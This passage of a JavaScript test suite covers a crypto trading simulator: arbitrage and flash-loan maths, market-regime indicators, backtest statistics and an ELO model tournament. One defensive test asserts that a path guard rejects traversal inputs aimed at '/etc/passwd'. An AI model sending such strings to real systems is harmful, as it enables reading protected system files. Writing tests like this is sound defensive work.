#!/usr/bin/env node

/**
 * TRADE ARENA - Unit & Integration Tests
 * Run with: npm test
 */

const { TradingEngine } = require("./trading-engine.js");
const {
  SecurityHelper,
  ArbitrageAnalyzer,
  FlashLoanSimulator,
} = require("./contract-helpers.js");
const {
  CrucibleTest,
  runCrucibleTest,
  calculateRSI,
  calculateATR,
  calculateSMA,
  classifyRegime,
  validateAllRegimes,
  buildIndicators,
} = require("./crucible-test.js");
const { TRADE_OLYMPICS } = require("./trade-olympics.js");
const {
  ARENA_COMPETITION,
  BOT_AI_MODELS,
  MODEL_SELECTION,
  callAIModel,
  getModelConfig,
} = require("./multi-ai-arena.js");
const { calculateSlippage } = require("./real-wallet.js");
const { CrucibleRealTrading } = require("./archive/crucible-real-trading.js"); // dice-roll engine, archived 2026-11-20 (ELO build) — kept only so the init/reset test below still runs; not loaded by the app
const {
  createRiskState,
  recordOpportunityResult,
  getRiskAdjustment,
} = require("./arb-risk-engine.js");
const {
  americanToProbability,
  removeVig,
  findSportsPredictionEdges,
} = require("./sports-odds-arb.js");
const {
  calculateFlashLoanArb,
  scanCrossDexFlashArb,
} = require("./cross-dex-arb-scanner.js");
const { isPathSafe } = require("./proxy.js");
const OnchainRegime = require("./crucible-regime.js");
const Lab = require("./regime-strategy-lab.js");

const tests = [];
let currentSuite = "";
let testFailures = 0;

const expect = (value) => ({
  toBeDefined: () => {
    if (value === undefined || value === null)
      throw new Error('Expected value to be defined');
  },
  toBeTruthy: () => {
    if (!value)
      throw new Error(`Expected ${value} to be truthy`);
  },
  toBe: (expected) => {
    if (value !== expected)
      throw new Error(`Expected ${expected}, got ${value}`);
  },
  toEqual: (expected) => {
    if (JSON.stringify(value) !== JSON.stringify(expected)) {
      throw new Error(
        `Expected ${JSON.stringify(expected)}, got ${JSON.stringify(value)}`,
      );
    }
  },
  toBeGreaterThan: (expected) => {
    if (value <= expected)
      throw new Error(`Expected > ${expected}, got ${value}`);
  },
  toBeGreaterThanOrEqual: (expected) => {
    if (value < expected)
      throw new Error(`Expected >= ${expected}, got ${value}`);
  },
  toBeLessThan: (expected) => {
    if (value >= expected)
      throw new Error(`Expected < ${expected}, got ${value}`);
  },
  toBeLessThanOrEqual: (expected) => {
    if (value > expected)
      throw new Error(`Expected <= ${expected}, got ${value}`);
  },
  toContain: (expected) => {
    if (!value.includes(expected))
      throw new Error(`Expected ${value} to contain ${expected}`);
  },
  toMatch: (pattern) => {
    if (!pattern.test(value))
      throw new Error(`Expected ${value} to match ${pattern}`);
  },
  // Floating point comparison. Used by the regime maths tests, where an exact
  // === would fail on representation error rather than on a real bug.
  toBeCloseTo: (expected, places = 2) => {
    const tolerance = Math.pow(10, -places) / 2;
    if (Math.abs(value - expected) > tolerance)
      throw new Error(`Expected ${value} to be within ${tolerance} of ${expected}`);
  },
  // Explicit numeric tolerance. `toBeCloseTo` is decimal-place based, which is
  // unusable for the distribution maths where the required epsilon is an
  // absolute float error (e.g. normal CDF vs 0.5 within 5e-10).
  toBeWithin: (expected, epsilon) => {
    if (!(Math.abs(value - expected) <= epsilon))
      throw new Error(
        `Expected ${value} to be within ${epsilon} of ${expected} ` +
          `(off by ${Math.abs(value - expected)})`,
      );
  },
  toBeUndefined: () => {
    if (value !== undefined)
      throw new Error(`Expected ${value} to be undefined`);
  },
  toThrow: (matcher) => {
    let threw = false;
    let error;
    try {
      value();
    } catch (e) {
      threw = true;
      error = e;
    }
    if (!threw) throw new Error('Expected function to throw, but it did not');
    if (matcher !== undefined) {
      const message = error && error.message ? error.message : String(error);
      const matches =
        typeof matcher === 'string'
          ? message.includes(matcher)
          : matcher.test(message);
      if (!matches)
        throw new Error(
          `Expected error message "${message}" to match ${matcher}`,
        );
    }
  },
});

const describe = (name, fn) => {
  currentSuite = name;
  fn();
};

const it = (name, fn) => {
  tests.push({ suite: currentSuite, name, fn });
};

describe("Trading Engine - Core Logic", () => {
  it("loads the real TradingEngine module", () => {
    const engine = new TradingEngine();
    expect(Array.isArray(engine.bots)).toBe(true);
    expect(engine.riskLimits.maxOpportunityAgeMs).toBe(45000);
  });

  it("filters stablecoins from market pairs", () => {
    const engine = new TradingEngine();
    const pairs = [
      { token: "WETH" },
      { token: "USDC" },
      { token: "ARB" },
      { token: "DAI" },
    ];
    expect(engine.filterStablecoins(pairs).map((pair) => pair.token)).toEqual([
      "WETH",
      "ARB",
    ]);
  });

  it("detects arbitrage opportunities with deterministic exchange prices", async () => {
    const engine = new TradingEngine();
    engine.fetchPrice = async (_token, exchange) =>
      exchange === "uniswap" ? 100 : 101;

    const opportunities = await engine.detectArbitrageOpportunities([
      { token: "WETH", volume: 100000, volatility: 2 },
      { token: "USDC", volume: 100000, volatility: 1 },
    ]);

    expect(opportunities.length).toBe(1);
    expect(opportunities[0].token).toBe("WETH");
    expect(opportunities[0].profitMargin).toBeGreaterThan(0.3);
  });

  it("calculates risk scores inside 0-100", () => {
    const engine = new TradingEngine();
    const risk = engine.calculateRiskScore(5, 0.5);
    expect(risk).toBeGreaterThanOrEqual(0);
    expect(risk).toBeLessThanOrEqual(100);
  });

  it("generates unique IDs", () => {
    const engine = new TradingEngine();
    expect(engine.generateId() === engine.generateId()).toBe(false);
  });
});

describe("Trading Engine - Volatility & Sizing", () => {
  it("calculates volatility from price history", () => {
    const engine = new TradingEngine();
    const analysis = engine.analyzeVolatility([
      2500, 2510, 2520, 2515, 2525, 2530,
    ]);
    expect(analysis.current !== undefined).toBe(true);
    expect(analysis.forecast1h !== undefined).toBe(true);
  });

  it("classifies low and high volatility", () => {
    const engine = new TradingEngine();
    expect(engine.analyzeVolatility([2500, 2501, 2502, 2503, 2504]).trend).toBe(
      "LOW",
    );
    expect(engine.analyzeVolatility([2500, 2700, 2300, 2800, 2200]).trend).toBe(
      "HIGH",
    );
  });

  it("reduces position size in high volatility", () => {
    const engine = new TradingEngine();
    const lowVol = engine.calculatePositionSize(10, 2, 10);
    const highVol = engine.calculatePositionSize(10, 8, 10);
    expect(parseFloat(lowVol.size)).toBeGreaterThan(parseFloat(highVol.size));
    expect(lowVol.riskReward).toBe(2.5);
  });
});

describe("Trading Engine - Signal & Execution", () => {
  it("generates buy signals for oversold conditions", () => {
    const engine = new TradingEngine();
    const signal = engine.generateTradeSignal({
      price: 2500,
      volume: 100000,
      rsi: 25,
      macd: { histogram: 0.5, prevHistogram: 0.4 },
      bollinger: { upper: 2600, lower: 2400, middle: 2500 },
    });
    expect(signal.action).toBe("BUY");
  });

  it("generates sell signals for overbought conditions", () => {
    const engine = new TradingEngine();
    const signal = engine.generateTradeSignal({
      price: 2500,
      volume: 100000,
      rsi: 85,
      macd: { histogram: -0.5, prevHistogram: -0.4 },
      bollinger: { upper: 2600, lower: 2400, middle: 2500 },
    });
    expect(signal.action).toBe("SELL");
  });

  it("records profitable paper trade execution", async () => {
    const engine = new TradingEngine();
    const bot = {
      id: engine.generateId(),
      name: "Test Bot",
      amount: 10,
      risk: "Moderate (5x leverage)",
    };
    const trade = await engine.executeTrade(bot, {
      type: "ARBITRAGE",
      profitMargin: 0.8,
      volatility: 2,
      buyPrice: 2500,
      sellPrice: 2525,
      timestamp: Date.now(),
      ttl: 45000,
    });

    expect(trade.botId).toBe(bot.id);
    expect(trade.status).toBe("CLOSED");
    expect(Number(trade.profit)).toBeGreaterThan(0);
  });

  it("expires stale opportunities before execution", async () => {
    const engine = new TradingEngine();
    const bot = {
      id: engine.generateId(),
      name: "Expiry Bot",
      amount: 10,
      risk: "Moderate (5x leverage)",
    };
    const trade = await engine.executeTrade(bot, {
      type: "ARBITRAGE",
      profitMargin: 1,
      volatility: 2,
      timestamp: Date.now() - 60000,
      ttl: 45000,
    });

    expect(trade.status).toBe("EXPIRED");
    expect(trade.profit).toBe(0);
  });
});

describe("Contract Helpers - Security & Simulation", () => {
  it("identifies stablecoins", () => {
    expect(SecurityHelper.isStablecoin("USDC")).toBe(true);
    expect(SecurityHelper.isStablecoin("USDT")).toBe(true);
    expect(SecurityHelper.isStablecoin("DAI")).toBe(true);
    expect(SecurityHelper.isStablecoin("ETH")).toBe(false);
  });

  it("assesses MEV risk and recommendations", () => {
    expect(
      SecurityHelper.analyzeMEVRisk({
        amountIn: 50,
        volatility: 8,
        liquidity: 50000,
      }).recommendation,
    ).toBe("WAIT");
    expect(
      SecurityHelper.analyzeMEVRisk({
        amountIn: 1,
        volatility: 2,
        liquidity: 5000000,
      }).recommendation,
    ).toBe("PROCEED");
  });

  it("estimates higher slippage for larger or lower-liquidity trades", () => {
    const small = SecurityHelper.estimateSlippage(1, 1000000, 3);
    const large = SecurityHelper.estimateSlippage(100, 1000000, 3);
    const lowLiq = SecurityHelper.estimateSlippage(10, 100000, 3);
    const highLiq = SecurityHelper.estimateSlippage(10, 10000000, 3);

    expect(large).toBeGreaterThan(small);
    expect(lowLiq).toBeGreaterThan(highLiq);
  });

  it("validates contract interaction inputs", () => {
    const valid = SecurityHelper.validateContractInteraction(
      "0x4200000000000000000000000000000000000006",
      "transfer",
      [],
    );
    const invalid = SecurityHelper.validateContractInteraction(
      "not-an-address",
      "transfer",
      [],
    );

    expect(valid.valid).toBe(true);
    expect(invalid.valid).toBe(false);
  });

  it("prevents path traversal directory escape", () => {
    const path = require("path");
    const baseDir = __dirname;

    const isPathSafe = (filepath) => {
      if (!filepath || typeof filepath !== "string") return false;
      const fullPath = path.resolve(baseDir, filepath);
      const relative = path.relative(baseDir, fullPath);
      return !relative.startsWith("..") && !path.isAbsolute(relative);
    };

    expect(isPathSafe("index.html")).toBe(true);
    expect(isPathSafe("./strategies/loader.js")).toBe(true);
    expect(isPathSafe("../../../etc/passwd")).toBe(false);
    expect(isPathSafe("/etc/passwd")).toBe(false);
  });
});

describe("Arbitrage & Flash Loan Simulators", () => {
  it("identifies viable arbitrage after fees", () => {
    const profitable = ArbitrageAnalyzer.calculateArbitrage(
      2500,
      2700,
      10000,
      1,
    );
    const unprofitable = ArbitrageAnalyzer.calculateArbitrage(
      2500,
      2501,
      10000,
      1,
    );

    expect(profitable.isViable).toBe(true);
    expect(Number(unprofitable.netProfit)).toBeLessThan(0);
  });

  it("detects triangular arbitrage", () => {
    const arb = ArbitrageAnalyzer.findTriangularArbitrage({
      "ETH/USD": 2500,
      "USD/USDC": 1,
      "USDC/ETH": 0.000401,
    });
    expect(arb.opportunity).toBe(true);
  });

  it("calculates flash loan liquidation and sandwich metrics", () => {
    const liquidation = FlashLoanSimulator.simulateLiquidation(100, 50, 2500);
    const sandwich = FlashLoanSimulator.simulateSandwich(100, 50, 100);

    expect(liquidation.flashLoanFee).toBe((100 * 0.0009).toFixed(4));
    expect(Number(liquidation.profit)).toBeGreaterThan(0);
    expect(Number(sandwich.totalProfit)).toBeGreaterThan(0);
  });
});

describe("Crucible Regime Coverage", () => {
  it("calculates RSI, ATR, and SMA indicators", () => {
    const closes = [
      101, 103, 102, 104, 106, 105, 107, 109, 108, 110, 111, 109, 108, 107, 106,
    ];
    const highs = [
      102, 104, 103, 105, 107, 106, 108, 110, 109, 111, 112, 110, 109, 108, 107,
    ];
    const lows = [
      99, 101, 100, 102, 104, 103, 105, 107, 105, 108, 109, 107, 106, 105, 104,
    ];

    expect(calculateRSI(closes, 14)).toBeGreaterThanOrEqual(0);
    expect(calculateRSI(closes, 14)).toBeLessThanOrEqual(100);
    expect(calculateATR(highs, lows, closes, 14)).toBeGreaterThan(0);
    expect(calculateSMA(closes, 5)).toBe(108.2);
  });

  it("classifies every required market regime", () => {
    expect(classifyRegime(65, 2, 110, 105)).toBe("BULL");
    expect(classifyRegime(35, 2, 100, 105)).toBe("BEAR");
    expect(classifyRegime(50, 6, 105, 105)).toBe("HIGH_VOL");
    expect(classifyRegime(50, 2, 105, 105)).toBe("CHOP");
  });

  it("passes the all-regime Crucible coverage validator", () => {
    const coverage = validateAllRegimes();
    expect(coverage.passed).toBe(true);
    expect(coverage.regimes.sort()).toEqual(
      ["BEAR", "BULL", "CHOP", "HIGH_VOL"].sort(),
    );
  });

  // ── REGRESSION GUARDS FOR THE INDICATOR BUGS ──────────────────────────────
  // Each of these failed before the fixes and must never fail again.

  it("REGRESSION: ATR averages over a window, not the whole array", () => {
    // 50 candles with a true range of exactly 3 on every bar. The old code
    // summed all 50 and divided by 14, returning 11.47% for a series whose
    // real ATR is ~2.8% - which then tripped classifyRegime's `atr > 5` test
    // and mislabelled an ordinary market as HIGH_VOL.
    const closes = Array.from({ length: 50 }, (_, i) => 100 + i);
    const highs = closes.map((c) => c + 2);
    const lows = closes.map((c) => c - 2);

    const atr = calculateATR(highs, lows, closes, 14);
    // Every bar has high-low = 4, which dominates the true range (the
    // close-to-close move is only 1). So ATR = 4 and ATR% = 4/149 * 100.
    expect(atr).toBeCloseTo((4 / 149) * 100, 4);
    expect(atr < 5).toBe(true); // must NOT read as HIGH_VOL

    // Feeding MORE history must not inflate ATR.
    const longer = Array.from({ length: 200 }, (_, i) => 100 + i);
    const longerAtr = calculateATR(
      longer.map((c) => c + 2),
      longer.map((c) => c - 2),
      longer,
      14,
    );
    expect(longerAtr < 5).toBe(true);
  });

  it("REGRESSION: RSI is neutral (50) on a flat series, not overbought", () => {
    expect(calculateRSI(Array(40).fill(100), 14)).toBe(50);
    // A strictly rising series is genuinely overbought and must still read 100.
    const rising = Array.from({ length: 40 }, (_, i) => 100 + i);
    expect(calculateRSI(rising, 14)).toBe(100);
  });

  it("REGRESSION: classifyRegime agrees across both implementations", () => {
    // crucible-test.js and crucible-regime.js must not drift apart, or the
    // panel and the unit tests would disagree about the same market.
    // Compare on real synthetic series rather than hand-fed indicator values:
    // a 2-candle series cannot produce RSI 65, so feeding indicators directly
    // would test nothing about agreement.
    const series = {
      bull: Array.from({ length: 60 }, (_, i) => 100 * (1 + i / 300)),
      bear: Array.from({ length: 60 }, (_, i) => 100 * (1 - i / 300)),
      chop: Array.from({ length: 60 }, (_, i) => 100 + Math.sin(i / 3) * 0.5),
      wild: Array.from({ length: 60 }, (_, i) => 100 * (1 + Math.sin(i / 2) * 0.25)),
    };

    for (const [name, closes] of Object.entries(series)) {
      const highs = closes.map((c, i) => Math.max(c, i ? closes[i - 1] : c) * 1.02);
      const lows = closes.map((c, i) => Math.min(c, i ? closes[i - 1] : c) * 0.98);
      const candles = { high: highs, low: lows, close: closes, timestamp: closes.map((_, i) => i) };

      const ind = buildIndicators(candles);
      const expected = classifyRegime(ind.rsi, ind.atrPercent, ind.price, ind.sma);
      const actual = OnchainRegime.classifyCandles(candles).regime;

      expect(actual).toBe(expected);
      // Keep the fixtures honest - if they all classified as CHOP the
      // comparison above would pass while testing nothing.
      expect(["BULL", "BEAR", "CHOP", "HIGH_VOL"]).toContain(actual);
    }
  });

  // ── ON-CHAIN REGIME BACKTEST ──────────────────────────────────────────────

  it("classifies a real generated trend as BULL and a downtrend as BEAR", () => {
    const up = OnchainRegime.candlesFromCloses(
      Array.from({ length: 60 }, (_, i) => [i * 3600000, 100 * (1 + i / 500)]),
    );
    expect(OnchainRegime.classifyCandles(up).regime).toBe("BULL");

    const down = OnchainRegime.candlesFromCloses(
      Array.from({ length: 60 }, (_, i) => [i * 3600000, 100 * (1 - i / 500)]),
    );
    expect(OnchainRegime.classifyCandles(down).regime).toBe("BEAR");
  });

  it("charges cost on BOTH legs, so costs always reduce P&L", () => {
    const candles = OnchainRegime.candlesFromCloses(
      Array.from({ length: 60 }, (_, i) => [i * 3600000, 100 + Math.sin(i / 3) * 5]),
    );
    const free = OnchainRegime.backtestStrategy(candles, {
      direction: "long", horizon: 1, costBps: 0, notional: 100,
    });
    const costed = OnchainRegime.backtestStrategy(candles, {
      direction: "long", horizon: 1, costBps: 80, notional: 100,
    });
    expect(free.trades).toBe(59);              // 60 candles - 1 bar of entry lookback
    expect(costed.netPnl).toBeLessThan(free.netPnl);
    // 80bps x 59 trades x $100 notional = $47.20 of unavoidable cost.
    expect(free.netPnl - costed.netPnl).toBeCloseTo(59 * 0.008 * 100, 6);
  });

  it("the random baseline is reproducible, not a fresh dice roll each run", () => {
    const candles = OnchainRegime.candlesFromCloses(
      Array.from({ length: 80 }, (_, i) => [i * 3600000, 100 + Math.sin(i / 4) * 8]),
    );
    const a = OnchainRegime.backtestRegime(candles, { costModel: "REALISTIC_1X" });
    const b = OnchainRegime.backtestRegime(candles, { costModel: "REALISTIC_1X" });
    expect(b.baselines.random.netPnl).toBe(a.baselines.random.netPnl);
    expect(b.strategy.netPnl).toBe(a.strategy.netPnl);
  });

  it("STRESS_1_5X costs strictly more than REALISTIC_1X", () => {
    const cfg = OnchainRegime.DEFAULT_CONFIG;
    expect(OnchainRegime.costBps(cfg, "STRESS_1_5X"))
      .toBeGreaterThan(OnchainRegime.costBps(cfg, "REALISTIC_1X"));
    // Round trip = (fee + slippage) charged on entry AND exit, so 2x.
    expect(OnchainRegime.costBps(cfg, "REALISTIC_1X"))
      .toBe((cfg.feeBps + cfg.slippageBps) * 2);
  });

  it("flags a regime mismatch instead of silently relabelling the data", () => {
    // A downtrend is BEAR; asking for BULL must be reported, not hidden.
    const down = OnchainRegime.candlesFromCloses(
      Array.from({ length: 60 }, (_, i) => [i * 3600000, 100 * (1 - i / 500)]),
    );
    const r = OnchainRegime.backtestRegime(down, { requestedRegime: "BULL" });
    expect(r.detectedRegime).toBe("BEAR");
    expect(r.requestedRegime).toBe("BULL");
    expect(r.regimeMismatch).toBe(true);

    const agree = OnchainRegime.backtestRegime(down, { requestedRegime: "BEAR" });
    expect(agree.regimeMismatch).toBe(false);
  });

  it("refuses to invent candles from junk input", async () => {
    // fetchCandles is async, so it REJECTS rather than throwing synchronously.
    // A sync expect(...).toThrow() would pass for the wrong reason here.
    let rejected = false;
    try {
      await OnchainRegime.fetchCandles("x", {
        fetchImpl: async () => ({ ok: true, json: async () => ({ prices: [] }) }),
      });
    } catch (e) {
      rejected = true;
      // Phase 3: crucible-regime.js now delegates to RegimeService, whose
      // fetchCandles throws its own message (the old "will not display a
      // number it cannot source" wording is gone). The behaviour the test
      // pins — junk input rejects, no candles are invented — is unchanged.
      expect(e.message).toContain("Could not fetch real market data");
    }
    expect(rejected).toBe(true);
    expect(OnchainRegime.candlesFromCloses(null).close).toEqual([]);
    expect(OnchainRegime.candlesFromCloses([[0, "NaN"], [1, null]]).close).toEqual([]);
  });

  // ── STRATEGY LAB: STATISTICS ──────────────────────────────────────────────

  describe("Strategy Lab - Statistics", () => {
    it("computes erf, the normal CDF and its inverse correctly", () => {
      expect(Math.abs(Lab.erf(0))).toBeLessThan(1e-7);
      // erf(1) = 0.8427008 to seven figures.
      expect(Lab.erf(1)).toBeCloseTo(0.8427008, 6);
      expect(Lab.erf(-1)).toBeCloseTo(-Lab.erf(1), 10);
      expect(Lab.normalCdf(0)).toBeWithin(0.5, 1e-9);
      expect(Lab.normalCdf(1.96)).toBeCloseTo(0.975, 3);
      expect(Lab.normalCdf(-1.96)).toBeCloseTo(0.025, 3);
      // Inverse round-trips back through the CDF.
      expect(Lab.normalCdf(Lab.normalQuantile(0.025))).toBeCloseTo(0.025, 4);
      expect(Lab.normalCdf(Lab.normalQuantile(0.975))).toBeCloseTo(0.975, 4);
    });

    it("runs a two-proportion z-test against a known result", () => {
      // 60/100 vs 50/100: pooled 0.55, se = sqrt(0.55*0.45*0.02) = 0.070357,
      // z = 0.10/0.070357 = 1.421338, two-sided p = 0.15522.
      const t = Lab.twoProportionZTest(60, 100, 50, 100);
      expect(t.z).toBeCloseTo(1.4213381, 5);
      expect(t.pValue).toBeCloseTo(0.15522, 4);
      // Identical proportions must give exactly zero difference.
      expect(Lab.twoProportionZTest(50, 100, 50, 100).z).toBeCloseTo(0, 10);
      // Empty samples cannot produce a spurious signal.
      expect(Lab.twoProportionZTest(0, 0, 5, 10).pValue).toBe(1);
    });

    it("Bonferroni correction tightens as more variants are tested", () => {
      expect(Lab.bonferroniAlpha(1)).toBe(0.05);
      expect(Lab.bonferroniAlpha(21)).toBeCloseTo(0.05 / 21, 12);
      expect(Lab.bonferroniAlpha(100)).toBeLessThan(Lab.bonferroniAlpha(21));
      expect(Lab.bonferroniAlpha(0)).toBe(0.05); // guards divide-by-zero
    });

    it("win-rate standard error matches the closed form", () => {
      // sqrt(0.25/n)
      expect(Lab.winRateSE(50, 100)).toBeCloseTo(0.05, 9);
      expect(Lab.winRateSE(75, 150)).toBeCloseTo(Math.sqrt(0.25 / 150), 9);
      expect(Lab.winRateSE(0, 0)).toBe(Infinity);
    });
  });

  // ── STRATEGY LAB: NO LOOK-AHEAD ───────────────────────────────────────────

  describe("Strategy Lab - Look-Ahead Safety", () => {
    // Synthetic price path, deterministic so the test is reproducible.
    const walk = (n, seed) => {
      const r = Lab.mulberry32(seed);
      const out = [];
      let p = 100;
      for (let i = 0; i < n; i++) {
        const z = (r() + r() + r() + r() + r() + r() - 3) * 0.7;
        p *= Math.exp(z * 0.01);
        out.push(p);
      }
      return out;
    };
    const toCandles = (close) => {
      const high = [];
      const low = [];
      for (let i = 0; i < close.length; i++) {
        const prev = i ? close[i - 1] : close[i];
        high.push(Math.max(close[i], prev) * 1.003);
        low.push(Math.min(close[i], prev) * 0.997);
      }
      return { open: close.slice(), high, low, close, timestamp: close.map((_, i) => i) };
    };

    it("REGRESSION: indicators never see the future", () => {
      // Truncating the series must leave every already-computed indicator
      // value bit-identical. If any indicator peeks forward, the value at
      // bar i will change when bars > i change - which is exactly how a
      // backtest manufactures an edge that does not exist.
      const long = toCandles(walk(1200, 11));
      const short = toCandles(walk(600, 11));
      const fLong = Lab.buildFeatures(long, Lab.expandVariants());
      const fShort = Lab.buildFeatures(short, Lab.expandVariants());

      let checked = 0;
      for (const period of Object.keys(fLong.sma)) {
        for (let i = 0; i < 600; i++) {
          const a = fLong.sma[period][i];
          const b = fShort.sma[period][i];
          if (a != null && b != null) {
            expect(a).toBe(b); // exact identity, not approximate
            checked++;
          }
        }
      }
      for (const period of Object.keys(fLong.rsi)) {
        for (let i = 0; i < 600; i++) {
          const a = fLong.rsi[period][i];
          const b = fShort.rsi[period][i];
          if (a != null && b != null) {
            expect(a).toBe(b);
            checked++;
          }
        }
      }
      for (const period of Object.keys(fLong.atrPct)) {
        for (let i = 0; i < 600; i++) {
          const a = fLong.atrPct[period][i];
          const b = fShort.atrPct[period][i];
          if (a != null && b != null) {
            expect(a).toBe(b);
            checked++;
          }
        }
      }
      for (let i = 0; i < 600; i++) {
        if (fLong.regime[i] != null && fShort.regime[i] != null) {
          expect(fLong.regime[i]).toBe(fShort.regime[i]);
        }
      }
      expect(checked > 1000).toBe(true); // the comparison actually ran
    });

    it("REGRESSION: a trade can never enter at the bar that produced its signal", () => {
      // The signal is computed from bar i; the earliest legal entry is i+1.
      // A backtest that enters at i has look-ahead baked in.
      const candles = toCandles(walk(400, 3));
      const variant = Lab.expandVariants()[0];
      const res = Lab.backtestVariant(candles, variant, { costBps: 0, horizon: 1 });
      for (const t of res.tradeList) {
        // entry was taken at i+1, and the exit at i+2 for a 1-bar hold
        expect(t.entry).toBe(candles.close[t.i + 1]);
        expect(t.exit).toBe(candles.close[t.i + 2]);
      }
    });
  });

  // ── STRATEGY LAB: NO FALSE POSITIVES ──────────────────────────────────────
  //
  // The single most valuable property of this lab: on a market with NO
  // exploitable structure it must report no edge. A search that always finds
  // an edge is just a random-number generator wearing a lab coat.

  describe("Strategy Lab - Validation", () => {
    const walk = (n, seed, drift) => {
      const r = Lab.mulberry32(seed);
      const out = [];
      let p = 100;
      for (let i = 0; i < n; i++) {
        const z = (r() + r() + r() + r() + r() + r() + r() + r() + r() + r() + r() + r() - 6) * 0.29;
        p *= Math.exp((drift || 0) + z * 0.01);
        out.push(p);
      }
      return out;
    };
    const toCandles = (close) => {
      const high = [];
      const low = [];
      for (let i = 0; i < close.length; i++) {
        const prev = i ? close[i - 1] : close[i];
        high.push(Math.max(close[i], prev) * 1.002);
        low.push(Math.min(close[i], prev) * 0.998);
      }
      return { open: close.slice(), high, low, close, timestamp: close.map((_, i) => i) };
    };

    it("FINDS a real edge when the market genuinely has one", () => {
      // Strong persistent drift = an exploitable trend. A correct search must
      // detect this; if it cannot find real structure, it cannot be trusted to
      // reject false structure either.
      const trending = toCandles(walk(4000, 7, 0.0008));
      const r = Lab.search(trending, { horizon: 10 });
      expect(r.hasEdge).toBe(true);
      expect(r.best.oos.winRate).toBeGreaterThan(r.best.control.winRate);
      expect(r.best.edgePp).toBeGreaterThan(r.best.noisePp);
      expect(r.best.pValue).toBeLessThan(r.alpha);
    });

    it("REGRESSION: finds NO edge on a random walk (no false positives)", () => {
      // Zero drift = no exploitable structure. The lab must say so rather than
      // promoting the luckiest of 21 variants to an "edge".
      const noise = toCandles(walk(4000, 99, 0));
      const r = Lab.search(noise, { horizon: 10 });
      expect(r.hasEdge).toBe(false);
      expect(r.verdict).toContain("NO EDGE");
    });

    it("REGRESSION: finds NO edge when costs exceed the typical bar move", () => {
      // 80bps round trip against a ~1% daily bar: a 1-bar hold cannot pay for
      // itself. The lab must not report an edge here.
      const noise = toCandles(walk(4000, 5, 0));
      const r = Lab.search(noise, { horizon: 1 });
      expect(r.hasEdge).toBe(false);
    });

    it("REJECTS an in-sample winner that does not hold out-of-sample", () => {
      // Selection happens on the first half only. If the reported winner were
      // chosen on the full sample, its OOS result would be contaminated.
      const candles = toCandles(walk(2000, 21, 0));
      const r = Lab.search(candles, { horizon: 4 });
      const n = candles.close.length;
      const split = Math.floor(n * 0.5);
      expect(r.split.is).toEqual([0, split]);
      expect(r.split.oos).toEqual([split, n]);
      // Finalists must be chosen from in-sample results only.
      expect(r.oosResults.length > 0).toBe(true);
      for (const o of r.oosResults) {
        // Each OOS run starts at the split, never before.
        expect(o.oos.tradeList.length === 0 || o.oos.tradeList[0].i >= split - 1).toBe(true);
      }
    });

    it("costs always reduce P&L, and STRESS_1_5X costs more than REALISTIC_1X", () => {
      const cfg = Lab.DEFAULT_CONFIG;
      expect(Lab.costBps(cfg, "REALISTIC_1X")).toBe((cfg.feeBps + cfg.slippageBps) * 2);
      expect(Lab.costBps(cfg, "STRESS_1_5X")).toBeGreaterThan(Lab.costBps(cfg, "REALISTIC_1X"));

      const candles = toCandles(walk(600, 13, 0.0005));
      const variant = Lab.expandVariants()[0];
      const free = Lab.backtestVariant(candles, variant, { costBps: 0, horizon: 4 });
      const costed = Lab.backtestVariant(candles, variant, { costBps: 80, horizon: 4 });
      expect(costed.netPnl).toBeLessThan(free.netPnl);
    });

    it("the coin-flip control is reproducible and trades the same bars", () => {
      const candles = toCandles(walk(600, 17, 0));
      const a = Lab.randomControl(candles, { costBps: 80, horizon: 4, rand: Lab.mulberry32(42) });
      const b = Lab.randomControl(candles, { costBps: 80, horizon: 4, rand: Lab.mulberry32(42) });
      expect(a.netPnl).toBe(b.netPnl);
      expect(a.trades).toBe(b.trades);
      // Roughly half the control's trades should be long, i.e. a real coin flip.
      const longs = a.tradeList.filter((t) => t.dir === 1).length;
      expect(longs > 0 && longs < a.trades).toBe(true);
    });

    it("refuses to search when there is too little data", () => {
      const tiny = toCandles(walk(40, 1, 0));
      const r = Lab.search(tiny, {});
      expect(typeof r.error).toBe("string");
      expect(r.hasEdge).toBeUndefined();
    });
  });

  it("runs a fast Crucible paper test with strict risk accounting", async () => {
    CrucibleTest.config.verbose = false;
    CrucibleTest.config.verifyResults = true;
    await runCrucibleTest(2, 0);

    expect(CrucibleTest.trades.length).toBe(2);
    CrucibleTest.trades.forEach((trade) => {
      expect(trade.verified).toBe(true);
      expect([30, -10, 0]).toContain(trade.pnl);
    });
  });
});

describe("Self-Evolving ELO Tournament System", () => {
  const tournamentModels = [
    { name: "ALPHA", provider: "test", elo: 1200 },
    { name: "BETA", provider: "test", elo: 1200 },
    { name: "GAMMA", provider: "test", elo: 1200 },
  ];

  it("initializes brackets and normalized global weights", () => {
    const summary = TRADE_OLYMPICS.reset({
      models: tournamentModels,
      persist: false,
      silent: true,
    });

    expect(summary.totalModels).toBe(3);
    expect(summary.totalBrackets).toBe(
      TRADE_OLYMPICS.METHODS.length *
        TRADE_OLYMPICS.TOKENS.length *
        TRADE_OLYMPICS.EDGE_TIERS.length,
    );

    const assignment = TRADE_OLYMPICS.getModelForTrade("ARBITRAGE", "BTC", 2);
    expect(assignment.isOlympics).toBe(true);
    expect(["ALPHA", "BETA", "GAMMA"].includes(assignment.model)).toBe(true);

    const weights = TRADE_OLYMPICS.getGlobalWeights();
    const totalWeight = weights.reduce((sum, item) => sum + item.weight, 0);

    expect(weights.length).toBe(3);
    expect(totalWeight).toBeGreaterThan(0.999);
    expect(totalWeight).toBeLessThan(1.001);
  });

  it("evolves ELO standings and global weights after tournaments", () => {
    TRADE_OLYMPICS.reset({
      models: tournamentModels,
      persist: false,
      silent: true,
    });

    const tournament = TRADE_OLYMPICS.runEloTournament({
      rounds: 2,
      random: () => 0.9,
    });
    const leaderboard = TRADE_OLYMPICS.getEloLeaderboard();
    const weights = TRADE_OLYMPICS.getGlobalWeights();

    expect(tournament.matches.length).toBe(6);
    expect(TRADE_OLYMPICS.MATCH_LOG.length).toBe(6);
    expect(leaderboard[0].elo).toBeGreaterThan(1200);
    expect(weights[0].model).toBe(leaderboard[0].model);
    expect(weights[0].weight).toBeGreaterThan(
      weights[weights.length - 1].weight,
    );
  });

  it("records trade matchups into bracket stats and ELO ratings", () => {
    TRADE_OLYMPICS.reset({
      models: tournamentModels.slice(0, 2),
      persist: false,
      silent: true,
    });

    const assignment = TRADE_OLYMPICS.getModelForTrade("SPOT LONG", "ETH", 2);
    const opponent = assignment.model === "ALPHA" ? "BETA" : "ALPHA";
    const beforeElo = TRADE_OLYMPICS.STANDINGS[assignment.model].elo;
    const entry = TRADE_OLYMPICS.recordTrade(assignment.bracket, {
